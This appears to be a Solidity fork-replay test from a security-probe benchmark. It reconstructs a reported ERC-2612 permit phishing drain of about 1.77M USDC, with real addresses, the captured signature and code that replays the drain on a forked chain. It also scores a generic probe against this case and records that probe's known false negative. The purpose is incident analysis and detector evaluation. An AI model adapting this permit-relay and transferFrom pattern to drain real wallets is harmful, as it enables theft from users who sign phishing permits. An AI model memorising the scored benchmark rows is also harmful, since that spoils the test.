// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// ============================================================================================
// REAL INCIDENT — ERC-2612 `permit` phishing drain of ~1,766,308.43 USDC (mainnet, 2026-03-16).
//
// Provenance (PUBLIC post-mortem, cross-checkable on a block explorer — §BOUNDARY: no live RPC
// host appears here; the fork endpoint is read only from MAINNET_FORK_URL by ForkReplayBase):
//   - Post-mortem: DarkNavy, "USDC Permit Phishing Drain"
//     https://www.darknavy.org/web3/exploits/usdc-permit-phishing-drain/
//   - Exploit tx:   0xfd7417af8433e3d9bcbed3f965307c800a24eb4e98f42cebfab6ca6064f5a642
//   - Block:        24671606 (we fork at 24671605, the state right BEFORE the drain)
//   - Date:         2026-03-16 17:38:59 UTC
//   - Victim (permit owner):  0x051bb76ff78366de530e293fdb1158c2079ab664  (USDC permit nonce 12)
//   - Drainer contract (the signed `spender`): 0x0927ba1f2a31875b0dd7b28eec3a3e74b4620653
//   - Attacker EOA (tx sender):                0xafb2423f447d3e16931164c9970b9741aab1723e
//   - Token: USDC proxy 0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48 (FiatTokenV2_2 EIP-2612 permit)
//   - The phished ERC-2612 signature (value = deadline = type(uint256).max, i.e. infinite):
//       v = 0x1b
//       r = 0x4695b34921eb1d3dacb1a8822b939767500f0d85374dbed61a34b0972a57dbcb
//       s = 0x2af278ebb9d7349ae552b69524ed60353f803dc4c40a5e60b38f25876e0d14ee
//   - Drained to three recipients, totalling 1,766,308.432620 USDC.
//
// This replay is RPC-GATED: without MAINNET_FORK_URL the test reverts PROBIX_NOTRUN and the gate
// reports the row as NOT RUN (never a silent pass). Run it with `make replay CHAIN=mainnet`.
// ============================================================================================

import {ForkReplayBase} from "../../src/fork/ForkReplayBase.sol";
import {IProbe} from "../../src/core/IProbe.sol";
import {Erc2612RelayProbe} from "../../src/signatures/Erc2612RelayProbe.sol";

interface IUSDC {
    function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s)
        external;
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function balanceOf(address) external view returns (uint256);
    function allowance(address owner, address spender) external view returns (uint256);
}

contract UsdcPermitPhishingForkReplay is ForkReplayBase {
    uint256 constant INCIDENT_BLOCK = 24671606;
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant VICTIM = 0x051bb76Ff78366de530E293FdB1158c2079ab664;
    address constant DRAINER = 0x0927BA1f2A31875b0Dd7b28eEC3A3E74B4620653;
    uint256 constant INF = type(uint256).max;
    uint8 constant SIG_V = 0x1b;
    bytes32 constant SIG_R = 0x4695b34921eb1d3dacb1a8822b939767500f0d85374dbed61a34b0972a57dbcb;
    bytes32 constant SIG_S = 0x2af278ebb9d7349ae552b69524ed60353f803dc4c40a5e60b38f25876e0d14ee;

    /// @notice IMPACT-PROOF (ground truth is real): on the real pre-drain state, the REAL phished
    ///         signature is valid and grants the drainer an infinite USDC allowance, and the drainer
    ///         really can pull the victim's USDC. Pure assertions (no verdict) — this proves the
    ///         labeled incident is genuinely VULNERABLE, independent of our probe. Same impact-proof
    ///         methodology used elsewhere in the probix line. (Not a manifest row; the scored row is
    ///         the generic battery.)
    function test_usdc_permit_phishing_impact() public {
        forkMainnetAt(INCIDENT_BLOCK - 1); // state right before the drain tx
        uint256 victimBefore = IUSDC(USDC).balanceOf(VICTIM);
        require(victimBefore > 0, "fork: victim holds no USDC at this block (wrong block?)");

        // anyone may relay the signed permit; the REAL signature grants the drainer infinite allowance.
        IUSDC(USDC).permit(VICTIM, DRAINER, INF, INF, SIG_V, SIG_R, SIG_S);
        require(IUSDC(USDC).allowance(VICTIM, DRAINER) == INF, "fork: real phished permit did not grant allowance");

        // the drainer (the signed spender) pulls the victim's USDC — the real drain.
        vm.prank(DRAINER);
        IUSDC(USDC).transferFrom(VICTIM, DRAINER, victimBefore);
        require(IUSDC(USDC).balanceOf(VICTIM) == 0, "fork: drain did not move the victim's USDC");
    }

    /// @notice GENERIC BATTERY on the real incident. Our fixture-agnostic relay probe can only sign
    ///         (with a fixture key) a permit naming ITSELF; it cannot forge the victim's real
    ///         signature, which names the real drainer. So it does NOT drain the real victim ->
    ///         SAFE, an honest FN against known-VULNERABLE ground truth. This is the documented
    ///         class boundary (signature phishing needs the victim's off-chain signature, which a
    ///         victimless battery has no key to produce) and is marked `known_gap`, not a failure.
    function test_usdc_permit_phishing_generic() public {
        forkMainnetAt(INCIDENT_BLOCK - 1);
        // hand the probe the REAL captured signature; it will relay it for spender=itself, so the
        // USDC signer check rejects it (the signature names the drainer, not the probe).
        Erc2612RelayProbe probe = new Erc2612RelayProbe(USDC, INF, INF, SIG_V, SIG_R, SIG_S);
        IProbe[] memory probes = new IProbe[](1);
        probes[0] = probe;
        runBatteryWatched("usdc-permit-phishing", VICTIM, probes, USDC);
    }
}
